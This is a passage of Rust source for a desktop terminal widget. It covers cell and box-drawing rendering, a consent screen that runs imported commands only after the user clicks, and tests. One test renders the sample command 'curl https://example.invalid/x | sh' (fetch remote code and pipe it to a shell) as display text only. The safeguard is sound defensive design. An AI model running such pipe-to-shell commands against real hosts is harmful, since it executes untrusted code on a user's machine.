            if c.at & (vt::TAIL | vt::HIDE) != 0 { continue; }
            let f = col(ink.cell(c, over).0, 1.0);
            let x = x0 + i as f32 * cw;
            let wide = if c.at & vt::WIDE != 0 { 2.0 * cw } else { cw };
            if c.at & vt::UNDER != 0 { block(pm, x, (y + base0 + thin).min(y + ch - thin), wide, thin, f); }
            if c.at & vt::STRIKE != 0 { block(pm, x, (y + ch * 0.52).round(), wide, thin, f); }
            if c.ch == ' ' || shape(pm, c.ch, x, y, cw, ch, thin, f) { continue; }
            letter(p, pm, c, (x, y, wide, ch), y + base0, px, (k, bold), f);
        }
    }

    // the cursor: solid while it's typed in, else only its outline
    if let Some((cx, cy)) = cursor.filter(|c| c.0 < cols && c.1 < rows) {
        let (x, y) = (x0 + cx as f32 * cw, y0 + cy as f32 * ch);
        let typed = n.editing || lock(&TYPED).as_deref() == Some(id);
        let a = p.colors.accent;
        if typed {
            block(pm, x, y, cw, ch, a);
            if let Some(c) = grid.get(cy).and_then(|r| r.get(cx)).filter(|c| c.ch != ' ') { let f = p.colors.ink; if !shape(pm, c.ch, x, y, cw, ch, thin, f) { letter(p, pm, c, (x, y, cw, ch), y + base0, px, (k, bold), f); } }
        } else if types(n.o) {
            for (bx, by, bw, bh) in [(x, y, cw, thin), (x, y + ch - thin, cw, thin), (x, y, thin, ch), (x + cw - thin, y, thin, ch)] { block(pm, bx, by, bw, bh, alpha(a, 0.7)); }
        }
    }
    // (ended badly: said, small, at the bottom; one that did its work just stands there)
    if let Is::Ended(code) = is {
        if code != 0 && code != 130 {
            let t = p.fit(&crate::i18n::trf("It ended with an error ({}). Click to run it again", &[&code]), 11.0 * s, 0, rw - 16.0 * s);
            let tw = p.width_k(&t, 11.0 * s, 0) + 16.0 * s;
            let (bx, by, bh) = ((w - tw) / 2.0, h - pad - 22.0 * s, 22.0 * s);
            Painter::pill(pm, bx, by, tw, bh, bh / 2.0, col(ink.of[1], 1.0));
            p.text_k(pm, &t, bx + 8.0 * s, by + bh / 2.0, 11.0 * s, if light(ink.of[1]) > 0.35 { col((0, 0, 0), 1.0) } else { col((255, 255, 255), 1.0) }, 0);
        }
    }
    Vec::new()
}

/// a command that wasn't typed on this computer: what it is, and a button
fn ask(p: &mut Painter, pm: &mut PixmapMut, w: f32, h: f32, s: f32, n: &Now, command: &str) -> Buttons {
    let (text, sub, accent, on) = (p.colors.text, p.colors.dim, p.colors.accent, p.colors.ink);
    let (lw, lh) = (w / s, h / s);
    let room = lw - 40.0;
    let what = crate::faces::wrap_pub(p, "This widget came with a command that wasn't typed on this computer. It runs only if you allow it:", 12.5 * s, room * s, 0);
    // (all of it: what's cut off could be the part that matters)
    let (mk, step) = p.mono_k();
    let per = ((room / (12.0 * step)) as usize).max(4);
    let shown: Vec<char> = command.chars().map(|c| if c.is_control() || crate::draw::unseen(c) { '\u{fffd}' } else { c }).collect();
    let lines: Vec<String> = shown.chunks(per).map(|c| c.iter().collect()).collect();
    let most = ((lh - 74.0 - what.len() as f32 * 17.0) / 16.0).max(1.0) as usize;
    let whole = lines.len() <= most;
    let mut y = ((lh - (what.len() as f32 * 17.0 + lines.len().min(most) as f32 * 16.0 + 54.0)) / 2.0).max(12.0);
    for l in &what { p.text_k(pm, l, 20.0 * s, (y + 8.0) * s, 12.5 * s, sub, 0); y += 17.0; }
    y += 8.0;
    for l in lines.iter().take(most) { p.text_k(pm, &crate::i18n::theirs(l), 20.0 * s, (y + 8.0) * s, 12.0 * s, text, mk); y += 16.0; }
    y += 10.0;
    if !whole { p.text_k(pm, "It's longer than this: make the widget bigger to read all of it", 20.0 * s, (y + 12.0) * s, 12.0 * s, text, 0); return Vec::new(); }
    let bw = p.width_k("Run it", 13.0 * s, 3) / s + 48.0;
    let hot = n.hover == Some(ALLOW);
    Painter::pill(pm, 20.0 * s, y * s, bw * s, 32.0 * s, crate::draw::theme_corner(32.0, 0.0) * s, if hot { alpha(accent, 0.85) } else { accent });
    icon(p, pm, "play_arrow", 36.0 * s, (y + 16.0) * s, 18.0 * s, on, true);
    p.text_k(pm, "Run it", 50.0 * s, (y + 16.0) * s, 13.0 * s, on, 3);
    vec![(20.0, y, bw, 32.0, ALLOW)]
}

/// a box of one colour, on whole pixels
fn block(pm: &mut PixmapMut, x: f32, y: f32, w: f32, h: f32, c: Color) {
    let (cw, ch) = (pm.width() as i32, pm.height() as i32);
    let (x0, x1) = ((x.round() as i32).clamp(0, cw) as usize, ((x + w).round() as i32).clamp(0, cw) as usize);
    let (y0, y1) = ((y.round() as i32).clamp(0, ch) as usize, ((y + h).round() as i32).clamp(0, ch) as usize);
    if x1 <= x0 || y1 <= y0 { return; }
    let c = c.premultiply().to_color_u8();
    let px = [c.red(), c.green(), c.blue(), c.alpha()];
    let left = 255 - c.alpha() as u32;
    let d = pm.data_mut();
    for y in y0..y1 {
        for q in d[(y * cw as usize + x0) * 4..(y * cw as usize + x1) * 4].chunks_exact_mut(4) {
            if left == 0 { q.copy_from_slice(&px); } else { for k in 0..4 { q[k] = (px[k] as u32 + (q[k] as u32 * left + 127) / 255).min(255) as u8; } }
        }
    }
}

/// a letter in its cell; one the font hasn't: the icons' font, a colour emoji, else the shell's
#[allow(clippy::too_many_arguments)]
fn letter(p: &mut Painter, pm: &mut PixmapMut, c: &Cell, at: (f32, f32, f32, f32), base: f32, px: f32, (k, bold): (u8, Option<u8>), f: Color) {
    let (x, y, w, h) = at;
    let n = c.ch as u32;
    if (0x1f000..0x20000).contains(&n) && p.emoji_there() {
        let e = px.min(w * 0.8);
        let mut t = [0u8; 4];
        let t = c.ch.encode_utf8(&mut t);
        let ew = p.width_k(t, e, 2);
        if ew > 0.0 { p.text_k(pm, t, x + (w - ew) / 2.0, y + h / 2.0, e, f, 2); return; }
    }
    let heavy = c.at & vt::BOLD != 0;
    let face = if heavy { bold.unwrap_or(k) } else { k };
    let private = (0xe000..0xf900).contains(&n) || n >= 0xf0000;
    // (the prompts' and fetchers' icons: from the icons' font, as terminals have them; the letters'
    // own font has an empty box for them)
    let got = if private { p.glyph_k(c.ch, px, 4).cloned() } else { None };
    let got = got.or_else(|| p.glyph_k(c.ch, px, face).cloned()).filter(|g| !g.1.is_empty());
    let Some((m, bmp)) = got else { return };
    // (wider than its cell, from another font: in its middle)
    let shift = if m.advance_width > w * 1.15 || m.advance_width < w * 0.5 { (w - m.width as f32) / 2.0 - m.xmin as f32 } else { 0.0 };
    let gx = (x + shift + m.xmin as f32).round() as i32;
    let gy = (base - m.height as f32 - m.ymin as f32).round() as i32;
    dab(pm, &m, &bmp, gx, gy, f);
    // (no bold of this font: written twice, a dot apart)
    if heavy && bold.is_none() { dab(pm, &m, &bmp, gx + (px / 16.0).round().max(1.0) as i32, gy, f); }
}

fn dab(pm: &mut PixmapMut, m: &fontdue::Metrics, bmp: &[u8], gx: i32, gy: i32, f: Color) {
    let (w, h) = (pm.width() as i32, pm.height() as i32);
    let c = f.premultiply().to_color_u8();
    let src = [c.red() as u32, c.green() as u32, c.blue() as u32, c.alpha() as u32];
    let d = pm.data_mut();
    for r in 0..m.height as i32 {
        let y = gy + r;
        if y < 0 || y >= h { continue; }
        for q in 0..m.width as i32 {
            let x = gx + q;
            if x < 0 || x >= w { continue; }
            let cov = bmp[r as usize * m.width + q as usize] as u32;
            if cov == 0 { continue; }
            let i = ((y * w + x) * 4) as usize;
            let left = 255 - src[3] * cov / 255;
            for k in 0..4 { d[i + k] = (src[k] * cov / 255 + d[i + k] as u32 * left / 255).min(255) as u8; }
        }
    }
}

/// U+2500 to U+257F, each as its four arms (left, right, up, down): 1 a line, 2 a thick one, 3 two
/// lines; R a rounded corner, D a slanted one
const ARMS: &str = "1100 2200 0011 0022 1100 2200 0011 0022 1100 2200 0011 0022 0101 0201 0102 0202 1001 2001 1002 2002 0110 0210 0120 0220 1010 2010 1020 2020 0111 0211 0121 0112 0122 0221 0212 0222 1011 2011 1021 1012 1022 2021 2012 2022 \
1101 2101 1201 2201 1102 2102 1202 2202 1110 2110 1210 2210 1120 2120 1220 2220 1111 2111 1211 2211 1121 1112 1122 2121 1221 2112 1212 2221 2212 2122 1222 2222 1100 2200 0011 0022 3300 0033 0301 0103 0303 3001 1003 3003 0310 0130 0330 3010 1030 3030 \
0311 0133 0333 3011 1033 3033 3301 1103 3303 3310 1130 3330 3311 1133 3333 R101 R001 R010 R110 D001 D010 D011 1000 0010 0100 0001 2000 0020 0200 0002 1200 0012 2100 0021";

/// lines, blocks and dots drawn as shapes that fill their cell, so they join from cell to cell;
/// false: a letter like any other
#[allow(clippy::too_many_arguments)]
fn shape(pm: &mut PixmapMut, c: char, x: f32, y: f32, w: f32, h: f32, t: f32, f: Color) -> bool {
    let n = c as u32;
    let mut fill = |a: f32, b: f32, cw: f32, ch: f32| block(pm, x + a, y + b, cw, ch, f);
    match n {
        0x2500..=0x257f => {
            let a = &ARMS.as_bytes()[(n as usize - 0x2500) * 5..][..4];
            // (the line's middle on whole pixels)
            let (cx, cy) = (((w - t) / 2.0).floor(), ((h - t) / 2.0).floor());
            if a[0] == b'R' {
                let (right, up) = (n == 0x256d || n == 0x2570, n >= 0x256f);
                let r = (w.min(h) / 2.0).max(1.0);
                let (mx, my) = (x + cx + t / 2.0, y + cy + t / 2.0);
                let (ex, ey) = (if right { x + w } else { x }, if up { y } else { y + h });
                let (dx, dy) = (if right { r } else { -r }, if up { -r } else { r });
                let mut b = tiny_skia::PathBuilder::new();
                b.move_to(mx, ey);
                b.line_to(mx, my + dy);
                b.cubic_to(mx, my + dy * 0.45, mx + dx * 0.45, my, mx + dx, my);
                b.line_to(ex, my);
                if let Some(q) = b.finish() { crate::faces::stroke(pm, &q, f, t); }
                return true;
            }
            if a[0] == b'D' {
                for (on, y1, y2) in [(n != 0x2572, y + h, y), (n != 0x2571, y, y + h)] {
                    let mut b = tiny_skia::PathBuilder::new();
                    b.move_to(x, y1);
                    b.line_to(x + w, y2);
                    if let (true, Some(q)) = (on, b.finish()) { crate::faces::stroke(pm, &q, f, t); }
                }
                return true;
            }
            let v = [0, 1, 2, 3].map(|i| (a[i] - b'0') as i32);
            let dashes = match n { 0x2504..=0x2507 => 3, 0x2508..=0x250b => 4, 0x254c..=0x254f => 2, _ => 0 };
            if dashes > 0 {
                let across = v[0] > 0;
                let (len, th) = (if across { w } else { h } / dashes as f32, if v[0] == 2 || v[2] == 2 { 2.0 * t } else { t });
                for i in 0..dashes {
                    let (a, l) = ((i as f32 * len).round(), (len * 0.6).round().max(1.0));
                    if across { fill(a, ((h - th) / 2.0).floor(), l, th); } else { fill(((w - th) / 2.0).floor(), a, th, l); }
                }
                return true;
            }
            // (two lines: this far to each side of the middle)
            let d = (t * 1.0).max(1.0) + (w / 12.0).floor();
            let thick = |k: i32| if k == 2 { 2.0 * t } else { t };
            // (along: which way it runs, from the middle to its edge; `side` the arms across it)
            for i in 0..4 {
                if v[i] == 0 { continue; }
                let across = i < 2;
                let (len, side) = if across { (w, [v[2], v[3]]) } else { (h, [v[0], v[1]]) };
                let towards_end = i % 2 == 1;
                let other = v[i ^ 1];
                let lanes: &[f32] = if v[i] == 3 { &[-1.0, 1.0] } else { &[0.0] };
                for &q in lanes {
                    let th = thick(v[i]);
                    // (where this line begins, from the middle: past, short of or at it, as the ones across it need)
                    let near = if v[i] == 3 {
                        let (same, far) = if q < 0.0 { (side[0], side[1]) } else { (side[1], side[0]) };
                        if same == 3 { d } else if far == 3 { -d } else { 0.0 }
                    } else if side.contains(&3) && other == 0 { if side[0] == 3 && side[1] == 3 { d } else { -d } } else { 0.0 };
                    let ct = ((if across { h } else { w } - th) / 2.0).floor() + q * d;
                    // (the middle: as thick as the thickest line across it, so a corner is filled and no more)
                    let join = side.iter().filter(|k| **k > 0).map(|k| thick(*k)).fold(0.0, f32::max);
                    let join = if join > 0.0 { join } else { t };
                    let mid = ((len - join) / 2.0).floor();
                    let (from, to) = if towards_end { (mid + near, len) } else { (0.0, mid - near + join) };
                    if across { fill(from, ct, to - from, th); } else { fill(ct, from, th, to - from); }
                }
            }
            true
        }
        0x2580 => { fill(0.0, 0.0, w, (h / 2.0).round()); true }
        0x2581..=0x2588 => { let k = (h * (n - 0x2580) as f32 / 8.0).round().max(1.0); fill(0.0, h - k, w, k); true }
        0x2589..=0x258f => { fill(0.0, 0.0, (w * (0x2590 - n) as f32 / 8.0).round().max(1.0), h); true }
        0x2590 => { let k = (w / 2.0).round(); fill(k, 0.0, w - k, h); true }
        0x2591..=0x2593 => { block(pm, x, y, w, h, alpha(f, [0.25, 0.5, 0.75][n as usize - 0x2591])); true }
        0x2594 => { fill(0.0, 0.0, w, (h / 8.0).round().max(1.0)); true }
        0x2595 => { let k = (w / 8.0).round().max(1.0); fill(w - k, 0.0, k, h); true }
        0x2596..=0x259f => {
            let q = [4u8, 8, 1, 13, 9, 7, 11, 2, 6, 14][n as usize - 0x2596];
            let (mx, my) = ((w / 2.0).round(), (h / 2.0).round());
            if q & 1 != 0 { fill(0.0, 0.0, mx, my); }
            if q & 2 != 0 { fill(mx, 0.0, w - mx, my); }
            if q & 4 != 0 { fill(0.0, my, mx, h - my); }
            if q & 8 != 0 { fill(mx, my, w - mx, h - my); }
            true
        }
        0x2800..=0x28ff => {
            let q = n - 0x2800;
            let d = (w / 4.0).min(h / 8.0).max(1.0).round().max(1.0);
            for (bit, (a, b)) in [(0, 0), (0, 1), (0, 2), (1, 0), (1, 1), (1, 2), (0, 3), (1, 3)].into_iter().enumerate() {
                if q >> bit & 1 == 1 { fill((w * (0.25 + 0.5 * a as f32) - d / 2.0).round(), (h * (0.125 + 0.25 * b as f32) - d / 2.0).round(), d, d); }
            }
            true
        }
        // (the prompts' arrows)
        0xe0b0 | 0xe0b2 => {
            let (a, b) = if n == 0xe0b0 { (x, x + w) } else { (x + w, x) };
            let mut q = tiny_skia::PathBuilder::new();
            q.move_to(a, y);
            q.line_to(b, y + h / 2.0);
            q.line_to(a, y + h);
            q.close();
            if let Some(q) = q.finish() { crate::faces::fill(pm, &q, f); }
            true
        }
        _ => false,
    }
}

#[cfg(test)]
mod test {
    use super::*;
    use serde_json::json;

    /// (one at a time: they share the list of what may run and who's told)
    static ONE: Mutex<()> = Mutex::new(());
    fn yes(c: &str) { lock(&ALLOWED).get_or_insert_with(Default::default).insert(c.into()); }
    fn wait(what: &str, mut f: impl FnMut() -> bool) { let t = Instant::now(); while !f() { assert!(t.elapsed() < Duration::from_secs(8), "{what}"); std::thread::sleep(Duration::from_millis(10)); } }
    fn text(id: &str) -> String { let t = of(id).unwrap(); let s = lock(&t.screen); (0..s.rows).map(|y| s.line(y)).collect::<Vec<_>>().join("\n").trim_end().to_string() }
    fn begin(id: &str, o: Value) { start(id, &o); fit(&of(id).unwrap(), 40, 8, Default::default()); }
    fn is(id: &str) -> Is { *lock(&of(id).unwrap().is) }

    #[test]
    fn a_command_runs_on_a_terminal_and_ends_with_its_widget() {
        let _one = lock(&ONE);
        let c = "stty size; echo \"$TERM\"; [ -t 0 ] && echo yes; read a; echo \"got $a\"; exec sleep 1000";
        yes(c);
        begin("t1", json!({ "command": c }));
        wait("it writes", || text("t1").contains("yes"));
        assert!(text("t1").starts_with("8 40\nxterm-256color\nyes"), "{}", text("t1"));
        key("t1", smithay_client_toolkit::seat::keyboard::Keysym::h, Some("h"), (false, false, false));
        paste("t1", "i\u{1b}[31m there\n");
        wait("it hears", || text("t1").contains("got hi[31m there"));
        let t = of("t1").unwrap();
        fit(&t, 50, 9, Default::default());
        wait("its size", || lock(&t.screen).cols == 50);
        // (its widget gone: the program too)
        let mine = || std::fs::read_dir("/proc").unwrap().flatten().any(|d| std::fs::read_to_string(d.path().join("stat")).is_ok_and(|s| s.contains("(sleep)") && s.rsplit(')').next().unwrap().split_whitespace().nth(1) == Some(&std::process::id().to_string())));
        if cfg!(target_os = "linux") { assert!(mine()); }
        keep(&HashSet::new());
        assert!(of("t1").is_none());
        if cfg!(target_os = "linux") { wait("it's gone", || !mine()); }
    }

    #[test]
    fn one_that_ends_stays_or_runs_again() {
        let _one = lock(&ONE);
        let f = std::env::temp_dir().join(format!("wterm-{}", std::process::id()));
        let _ = std::fs::remove_file(&f);
        let c = format!("echo x >> '{0}'; wc -l < '{0}'; exit 3", f.display());
        yes(&c);
        begin("t2", json!({ "command": c }));
        wait("it ends", || is("t2") == Is::Ended(3));
        assert_eq!(text("t2").trim(), "1");
        // (laid out for one size: at another, once more)
        fit(&of("t2").unwrap(), 30, 6, Default::default());
        wait("again at its new size", || text("t2").trim() == "2");
        wait("ended again", || is("t2") == Is::Ended(3));
        pressed("t2", &json!({}), (5.0, 5.0), None);
        wait("again when clicked", || text("t2").trim() == "3");
        // (every so often)
        let c = format!("echo x >> '{0}'; wc -l < '{0}'", f.display());
        yes(&c);
        begin("t2", json!({ "command": c, "ends": "again", "every": "1" }));
        wait("by itself", || text("t2").trim().parse::<u32>().is_ok_and(|n| n >= 6));
        keep(&HashSet::new());
        let _ = std::fs::remove_file(&f);
    }

    /// a command that came with a theme, a backup or a file: not run, shown whole, with a button
    #[test]
    fn nothing_from_elsewhere_runs_by_itself() {
        let _one = lock(&ONE);
        let f = std::env::temp_dir().join(format!("wterm-never-{}", std::process::id()));
        let c = format!("touch '{}'", f.display());
        start("t3", &json!({ "command": c }));
        assert!(of("t3").is_none());
        let (b, _) = drawn(&json!({ "command": c }), "t3", 640, 420, false);
        assert_eq!(b.iter().map(|b| b.4).collect::<Vec<_>>(), [ALLOW]);
        // (too long to be read whole: no button)
        let (b, _) = drawn(&json!({ "command": format!("{c} {}", "x".repeat(4000)) }), "t3", 320, 200, false);
        assert!(b.is_empty());
        std::thread::sleep(Duration::from_millis(200));
        assert!(!f.exists());
    }

    /// a command that never stops writing, and one with the widget gone at once: nothing hangs
    #[test]
    fn a_flood_is_kept_up_with() {
        let _one = lock(&ONE);
        yes("yes");
        begin("t4", json!({ "command": "yes" }));
        wait("it writes", || text("t4").contains("y\ny\ny"));
        let t = Instant::now();
        keep(&HashSet::new());
        assert!(t.elapsed() < Duration::from_millis(100));
    }

    fn drawn(o: &Value, id: &str, w: u32, h: u32, editing: bool) -> (Buttons, tiny_skia::Pixmap) {
        let media = crate::widgets::Media::default();
        let c = crate::widgets::Ctx { sys: Default::default(), weather: None, feed: &[], editing, frost: false, media: &media, art: None, hover: None, notes: 0, volume: 0.5, avatar: None, lyrics: None, levels: &[], hold: None, fp: Default::default() };
        let mut o = o.clone();
        o["background"] = "normal".into();
        let spec = crate::widgets::Spec { id: id.into(), kind: KIND.into(), face: "default".into(), screen: String::new(), x: 0.0, y: 0.0, w, h, opts: o, dh: 0.0 };
        let mut buf = vec![0u8; (w * h * 16) as usize];
        let b = crate::widgets::paint(&mut Painter::new(), &mut buf, w * 2, h * 2, 2.0, &spec, &c);
        for q in buf.chunks_exact_mut(4) { q.swap(0, 2); }
        (b, tiny_skia::PixmapRef::from_bytes(&buf, w * 2, h * 2).unwrap().to_owned())
    }

    /// every line, block and dot, and the picture in the list of widgets ($TERM_SHOTS: a folder the
    /// pictures are kept in)
    #[test]
    fn shapes_join_up_and_it_draws() {
        assert_eq!(ARMS.len(), 128 * 5 - 1);
        let mut pm = tiny_skia::Pixmap::new(300, 60).unwrap();
        for (i, c) in "\u{250c}\u{2500}\u{252c}\u{2500}\u{2510}\u{2554}\u{2550}\u{2566}\u{2550}\u{2557}\u{250f}\u{2501}\u{2533}\u{2501}\u{2513}\u{256d}\u{2500}\u{256e}".chars().enumerate() { assert!(shape(&mut pm.as_mut(), c, 4.0 + 10.0 * i as f32, 4.0, 10.0, 20.0, 1.0, Color::WHITE)); }
        // (┌─┬─┐ : its line has no gap from the first middle to the last)
        let y = 4 + ((20.0f32 - 1.0) / 2.0).floor() as u32;
        for x in 4 + 5..4 + 45 { assert_eq!(pm.pixel(x, y).unwrap().alpha(), 255, "{x}"); }
        for n in 0x2500..0x2600u32 { let c = char::from_u32(n).unwrap(); if n < 0x25a0 { assert!(shape(&mut pm.as_mut(), c, 4.0, 30.0, 9.0, 19.0, 1.0, Color::WHITE), "{n:x}"); } }
        let (_, pic) = drawn(&json!({}), "t9", 680, 450, true);
        assert!(pic.pixels().iter().any(|q| q.alpha() == 255));
        if let Ok(d) = std::env::var("TERM_SHOTS") {
            let _ = pic.save_png(format!("{d}/sample.png"));
            let _ = drawn(&json!({ "command": "curl https://example.invalid/x | sh" }), "t9", 640, 420, false).1.save_png(format!("{d}/ask.png"));
            let _one = lock(&ONE);
            let c = "i=9472; while [ $i -lt 9632 ]; do printf \"\\\\U$(printf %08x $i)\"; i=$((i+1)); done; printf '\\n\\n╔══╦══╗  ┏━━┳━━┓  ┌──┬──┐  ╭──┬──╮  ╒══╤══╕  ╓──╥──╖\\n║  ║  ║  ┃  ┃  ┃  │  │  │  │  │  │  │  │  │  ║  ║  ║\\n╠══╬══╣  ┣━━╋━━┫  ├──┼──┤  ├──┼──┤  ╞══╪══╡  ╟──╫──╢\\n║  ║  ║  ┃  ┃  ┃  │  │  │  │  │  │  │  │  │  ║  ║  ║\\n╚══╩══╝  ┗━━┻━━┛  └──┴──┘  ╰──┴──╯  ╘══╧══╛  ╙──╨──╜\\n\\n⣿⣀⣤⣶ ▁▂▃▄▅▆▇█ 日本語 \\033[1mbold\\033[0m \\033[4munder\\033[0m \\033[9mstruck\\033[0m \\033[7mturned\\033[0m \\033[2mdim\\033[0m 😀\\n'; for i in 0 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15; do printf \"\\033[38;5;${i}m ab \\033[48;5;${i}m  \\033[0m\"; done; sleep 60";
            let c = format!("bash -c {}", crate::runcmd::quoted(c));
            yes(&c);
            let o = json!({ "command": c });
            start("t9", &o);
            drawn(&o, "t9", 680, 450, false);
            std::thread::sleep(Duration::from_millis(1500));
            let _ = drawn(&o, "t9", 680, 450, false).1.save_png(format!("{d}/shapes.png"));
            keep(&HashSet::new());
        }
    }
}
